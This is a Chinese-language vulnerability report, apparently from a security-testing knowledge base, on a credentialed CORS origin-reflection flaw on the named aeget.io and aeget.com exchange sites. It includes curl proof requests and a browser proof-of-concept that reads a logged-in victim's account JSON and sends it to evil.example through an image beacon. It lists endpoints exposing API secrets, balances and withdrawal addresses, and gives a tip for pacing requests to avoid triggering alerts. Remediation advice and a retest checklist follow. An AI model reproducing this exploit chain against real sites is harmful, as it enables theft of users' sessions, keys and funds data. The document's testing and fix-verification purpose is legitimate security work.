# aeget.io / aeget.com 已登录态接口 CORS 任意 Origin 反射 → 跨站读取会话数据

## 1. 结论

目标对 **带登录态的 `/uc/u/*`、`/pro/u/*` 接口**同样按请求 Origin 原样回填：

- `access-control-allow-origin: <攻击者 Origin>`
- `access-control-allow-credentials: true`
- `access-control-expose-headers: Set-Cookie`
- `vary: Origin`

并且服务端**同时接受**两种鉴权：`Authorization: <JWT>` 与 `Cookie: token=<JWT>`。
前端登录时把 JWT 写成 **domain cookie**（`domain=.aeget.io` / `.aeget.com`）、`Secure`、`SameSite=None`。

三者叠加 = 任意第三方页面 `fetch(..., {credentials:'include'})` 自动带上受害者 token，跨站读出其账户数据。

> 与库内 `aeget-public-api-cors-any-origin-credentials`（id 491，公开行情路由、无凭据、medium）的区别：
> 本条打的是需要登录的用户中心接口，利用链是**会话数据窃取**，评级 high。CORS 判定方法两篇一致。

## 2. 前置条件

1. 受害者在 `aeget.io` 或 `aeget.com` 正常登录，前端据此写入：
   `token=<JWT>; path=/; domain=.aeget.io; secure; SameSite=None;`（两端同构，域名按主域后缀生成）。
2. 攻击者控制任意站点（本环境用 `http://127.0.0.1:8000` 演练）。
3. 目标域对 API 路径不下 JS 挑战页（需实测；挑战页会让 `credentials:'include'` 的跨站请求拿不到 JSON）。

## 3. 服务端验证（curl）

### 3.1 主证明：任意 Origin 反射 + 凭据 + Cookie 鉴权

```http
GET /uc/u/user/infos HTTP/2
Host: aeget.io
Origin: http://127.0.0.1:8000
Cookie: token=<VICTIM_JWT>
```

```http
HTTP/2 200
access-control-allow-origin: http://127.0.0.1:8000
access-control-allow-credentials: true
access-control-expose-headers: Set-Cookie
vary: Origin
content-length: 762

{"code":0,"data":{"id":"<MASKED_UID>","email":"<REDACTED>", ...}}
```

一行命令：

```bash
curl -sk -D- -H 'Origin: http://127.0.0.1:8000' \
     -H 'Cookie: token=<VICTIM_JWT>' \
     'https://aeget.io/uc/u/user/infos'
```

同后端 `https://aeget.com/uc/u/user/infos` 结果一致（200 / 762B，同样反射 ACAO + ACAC true）。

### 3.2 预检放行任意 Origin 的 GET 与自定义头

```http
OPTIONS /uc/u/user/infos HTTP/2
Host: aeget.io
Origin: https://evil.example
Access-Control-Request-Method: GET
Access-Control-Request-Headers: authorization
```

```http
HTTP/2 200
access-control-allow-origin: https://evil.example
access-control-allow-credentials: true
access-control-allow-headers: authorization
access-control-allow-methods: GET
```

### 3.3 双鉴权通道确认（决定危害等级的关键）

```bash
# 通道 A：Cookie
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' -H 'Cookie: token=<JWT>' 'https://aeget.io/uc/u/user/infos'
# 通道 B：Authorization
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' -H 'Authorization: <JWT>' 'https://aeget.io/uc/u/user/infos'
# 无凭据对照
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' 'https://aeget.io/uc/u/user/infos'
```

实测：A、B 均 `200 762`；无凭据 `403 0`。
**浏览器跨站只能自动带 Cookie，带不了自定义 Authorization 头** —— 所以 Cookie 通道是这条链成立的必要条件。

### 3.4 前端 Cookie 属性来源（判定 SameSite=None 的证据）

```bash
curl -sk 'https://aeget.io/static/js/main.<hash>.chunk.js' | grep -o 'setSharedCookie[^;]*;[^;]*;[^;]*;'
```

bundle 内实测片段：

```javascript
setSharedCookie(t, e) {
  const o = `${t}=${e}; path=/; domain=${this.getMainDomain()}; secure; SameSite=None;`;
  document.cookie = o;
}
setTicAndUc(t) {
  const { token: e } = t;
  this.token = e;
  this.setSharedCookie("token", e);
}
// getMainDomain(): 取 hostname 后两段，返回 "."+ 该值 → .aeget.io / .aeget.com
```

即：token 被主动写成主域级、跨站可携带的 cookie（非 HttpOnly，也无需读 `document.cookie`，浏览器会自动附在请求上）。

## 4. 浏览器侧 PoC（攻击者页面）

```html
<!-- https://evil.example/cors.html -->
<script>
fetch('https://aeget.io/uc/u/user/infos', {credentials:'include'})
  .then(r => r.text())
  .then(d => { new Image().src = 'https://evil.example/log?d=' + encodeURIComponent(d); });
</script>
```

受害者在同浏览器登录过 aeget 后访问该页，`d` 即为受害者 JSON。
批量时按接口列表串行拉取、每个只发一次（降低风控与告警）。

## 5. 受影响的已登录接口（实测/据前端调用链）

| 接口 | 内容 |
|---|---|
| `/uc/u/user/infos` | 手机、邮箱、KYC 状态、UID（实测 762B） |
| `/uc/u/apiUser/list` | 长期 API Key/SecretKey（secretKey 为可逆 base64，见库内条目） |
| `/pro/u/balance/list` | 各币种余额 |
| `/pro/u/withdraw/address/list` | 提现白名单/收款地址 |

规律：凡 `/uc/u/*`、`/pro/u/*` 前缀下挂网关 CORS 过滤器的路由，未做 Origin 白名单，全部按 Origin 反射。

## 6. 判据（全中才算成立）

1. 响应 `access-control-allow-origin` **等于我方 Origin 的字符串**（不是 `*`）；
2. 同响应 `access-control-allow-credentials: true`；
3. 同一请求 `Cookie: token=<JWT>` 返回 200 且 body 含真实用户字段；
4. 无凭据对照返回 403 / 空 body（证明鉴权真实生效，排除免鉴权接口）；
5. 目标域对 API 路径不下 JS 挑战页；
6. 阴性对照：不带 Origin 或 Origin 与目标同源时无 ACAO 头（排除反代/CDN 统一注入）。

## 7. 常见失败原因

- **只测 `Origin: https://<目标域>`**：同源不回 ACAO，会误判"不反射"。必须用外部域。
- **拿 Authorization 测通就认为浏览器可利用**：跨站 fetch 带不了自定义头，必须验证 Cookie 通道。
- **Cookie 不是 domain + SameSite=None**：默认 `SameSite=Lax` 的 cookie 在跨站 fetch 中不携带，链断。必须核对 Set-Cookie 或前端赋值串。
- **忽略 JS 挑战**：同集团另一前台域带 `fl_js_validator` 挑战（Cloudflare），跨站请求会被挑战页中断，返回 200 但 body 是 HTML。用 `grep -c 'access-control-allow-origin'` 和 body 首字符 `{` 双向确认。
- **用 `curl -I`（HEAD）**：部分网关只给 GET 挂 CORS 过滤器，HEAD 无头导致假阴性。
- **只看到 `ACAO: *`**：那是通配 CORS，带不了凭据，危害降级为公开数据读取。

## 8. 修复建议（供复测时对照）

- CORS 侧改为**精确白名单**（只允许 `https://aeget.io`、`https://aeget.com`），未命中不给 ACAO/ACAC；
- 把会话凭据从 JS 可写的 domain cookie 改为 `HttpOnly; Secure; SameSite=Strict` 的同站 cookie，或改用 `Authorization` 头 + 内存态 token（刷新用 refresh token）；
- 去掉 `access-control-expose-headers: Set-Cookie`。

## 9. 复测清单

```
[ ] /uc/u/user/infos   Origin 反射 + ACAC true + Cookie 鉴权 200
[ ] /uc/u/apiUser/list 同上
[ ] /pro/u/balance/list
[ ] /pro/u/withdraw/address/list
[ ] OPTIONS 预检放行
[ ] 无凭据 403 对照
[ ] 无 Origin 时无 ACAO（阴性对照）
[ ] 前端 bundle 中 token cookie 的 domain/SameSite 属性
[ ] 浏览器侧 credentials:'include' 实际读到 JSON
```
